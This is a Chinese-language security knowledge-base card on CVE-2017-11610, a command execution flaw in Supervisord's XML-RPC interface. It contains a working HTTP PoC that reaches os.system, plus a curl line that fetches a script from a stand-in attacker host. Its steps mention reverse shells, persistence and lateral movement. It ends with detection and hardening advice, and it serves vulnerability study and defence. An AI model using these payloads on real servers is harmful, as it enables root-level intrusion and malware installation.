---
id: web-python-framework-supervisord-xmlrpc-dotted-method-os-system-rce
title: Supervisord XML-RPC 方法名点号遍历：supervisor.supervisord.options.warnings.linecache.os.system 调到 os.system 执行命令（CVE-2017-11610）
type: scenario
domain: web
path: web/python/framework
technique: supervisord-xmlrpc-dotted-method-traversal-os-system-rce
tags:
- python
- supervisor
- supervisord
- xmlrpc
- rce
- method-traversal
- os-system
- 9001
cve:
- CVE-2017-11610
severity: critical
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1349
  verified_at: '2026-12-17T07:10:13+08:00'
  notes: 已对照原文全文与11张图片核对：/RPC2 XML-RPC 报文、methodName supervisor.supervisord.options.warnings.linecache.os.system、端口9001、CVE-2017-11610均与原文payload一致；原文未给受影响版本，未设置affected_versions；属性链原理为公开分析，未本地复现，保留confidence=medium。
url: /docs/web/python/framework/web-python-framework-supervisord-xmlrpc-dotted-method-os-system-rce/
draft: false
kb_aliases:
- Supervisord XML-RPC RCE
- CVE-2017-11610
- supervisor.supervisord.options.warnings.linecache.os.system
- Supervisord /RPC2 命令执行
- supervisord 9001 未授权 RCE
- supervisor 方法名遍历
---

## 一句话结论

supervisord 的 XML-RPC 接口（`POST /RPC2`，常见 9001 端口）按点号拆分 `<methodName>` 后沿对象属性逐级 `getattr`，未把可调用对象限制在已注册 RPC 方法白名单内；发送 `supervisor.supervisord.options.warnings.linecache.os.system` 即可沿属性链走到 Python 标准库 `os.system`，把命令放进 `<string>` 参数即以 supervisord 进程权限执行任意命令（CVE-2017-11610）。

## 原理

- **XML-RPC 控制面**：supervisord 是 Python 写的进程守护工具，supervisorctl 通过 XML-RPC（`[inet_http_server]` 配置的 HTTP 端口，接口路径 `/RPC2`，常见 9001；或 unix socket）调用 `supervisor.*` 命名空间下的 RPC 方法管理子进程。
- **点号方法名被逐级解析**：服务端分发 `<methodName>` 时按 `.` 拆分，对命名空间对象逐级 `getattr`（只拒绝下划线 `_` 开头的段），而不是对照已注册方法白名单。于是可以从 `supervisor` 命名空间对象一路 `getattr` 到命名空间之外的任意 Python 对象。
- **为什么这条链能到 `os.system`**：`supervisor.supervisord` 是运行中的 supervisord 实例；`.options` 是其 `ServerOptions` 配置对象；`.warnings` 对应 Python 标准库 `warnings` 模块（标准库 `warnings` 导入 `linecache`，`linecache` 又导入 `os`），因此 `.linecache` 得到标准库 `linecache` 模块、`.os` 得到标准库 `os` 模块、`.system` 即 `os.system` 函数。XML-RPC 把请求里唯一的 `<string>` 参数作为实参调用它，等价于 `os.system(命令)`，在 supervisord 进程上下文里经 `/bin/sh -c` 执行。
- **权限**：命令以 supervisord 进程身份执行；supervisord 生产上常以 root 运行（管理需要特权的守护进程），命中后通常直接是 root 命令执行。
- **前提**：XML-RPC HTTP 端口对攻击者可达（绑定 0.0.0.0 且防火墙放行）；若 `[inet_http_server]` 配了 username/password，需要先满足 HTTP Basic 认证（CVE 描述写作 remote authenticated users），未配置认证的部署可直接利用。

## 触发条件

- 目标运行 supervisord，且 XML-RPC 的 HTTP 服务（`[inet_http_server]`，常见 9001，路径 `/RPC2`）对攻击者可达。
- 目标版本存在该 CVE 的 XML-RPC 方法名点号遍历缺陷。
- 未配置认证，或攻击者掌握/可满足该接口的 HTTP Basic 凭据。
- supervisord 进程权限即所得权限（常见为 root）。

## 利用步骤

1. 发现暴露的 supervisord XML-RPC：9001 端口、`/RPC2` 有 XML-RPC 响应或 fault，或响应带 `supervisor` 特征；可先用合法的 `supervisor.getState` 探测接口是否可达。
2. 向 `/RPC2` POST XML-RPC 请求，`<methodName>` 填 `supervisor.supervisord.options.warnings.linecache.os.system`，`<params>` 中放一个 `<string>命令</string>`。
3. 用 `id`/`whoami`/写文件等验证；`os.system` 返回整型退出码，XML-RPC 响应中会返回该 int。
4. 无直接回显时改用写文件、反弹 shell 或外带；成功后按需持久化/横向。

## PoC

```http
POST /RPC2 HTTP/1.1
Host: target:9001
Content-Type: application/x-www-form-urlencoded

<?xml version="1.0"?>
<methodCall>
  <methodName>supervisor.supervisord.options.warnings.linecache.os.system</methodName>
  <params>
    <param><string>id</string></param>
  </params>
</methodCall>
```

同链把 `<string>` 换成任意命令即可（`os.system` 经 `/bin/sh -c` 执行，支持 `;`、`|`、重定向、`curl ... -o ...` 等）；原文中挖矿木马就是用这条请求让主机下载并执行后续脚本的。原文 XML 里出现的 `\u0002` 是换行/空白在采集时被替换的残留，实际发送用正常换行的 XML 即可。

```text
<methodName>supervisor.supervisord.options.warnings.linecache.os.system</methodName>
<params><param><string>curl -fsSL http://attacker.example/p.sh -o /tmp/p.sh</string></param></params>
```

## 变体与关联

- 同一漏洞可用其它属性链走到命令执行，或把 `os.system` 换成链上其它可达的可调用对象；公开 PoC 最常用本卡的 `warnings.linecache.os.system` 链。
- 同文挖矿木马把本入口与 Nexus Repository Manager 3 CVE-2019-7238（extdirect `previewAssets` JEXL 注入）、ThinkPHP 5.x captcha RCE 并列批量投放下载命令；那两条见既有卡 [[web-java-component-nexus-extdirect-previewassets-jexl-injection-rce]]、[[web-php-framework-thinkphp-5x-invokefunction-captcha-rce]]。
- 同协议相关：[[web-generic-ssrf-xmlrpc-method-url-param-server-fetch]]（XML-RPC 方法 URL 参数 SSRF）、[[pentest-initial-access-python-xmlrpc-secure-cmd-passcode-bruteforce]]（Python SimpleXMLRPCServer 命令接口 passcode 爆破）、[[ai-security-mcp-security-xmlrpc-execute-command-token-leak]]（XML-RPC execute_command）。
- 边界：`[inet_http_server]` 只监听 127.0.0.1 或只开 unix socket 时，需本地访问/SSRF/隧道才能打到；打到后能否利用取决于版本是否已修复该 CVE。

## 检测与防御

- 检测：`/RPC2` 的 POST 请求体中 `<methodName>` 出现 `warnings.linecache`、`supervisord.options`、`os.system` 等非 `supervisor.<注册方法>` 的点号链；9001 端口暴露在非管理网段；supervisord 进程拉起 `sh -c`、`curl`、`wget` 等异常子进程；supervisord 日志出现未知 RPC 方法调用。
- 防御：`[inet_http_server]` 只监听 127.0.0.1 或改用 unix socket，并用防火墙/安全组限制 9001 来源；配置 username/password（HTTP Basic）；升级 Supervisor 到修复版本（公开信息为 3.3.3 及之后）；supervisord 以非 root 用户运行；排查公网/内网暴露的 9001 与 `/RPC2`。
- 应急：检查 supervisord 子进程树、`/tmp` 与 `/var/log/supervisor` 新增文件、异常出网连接。
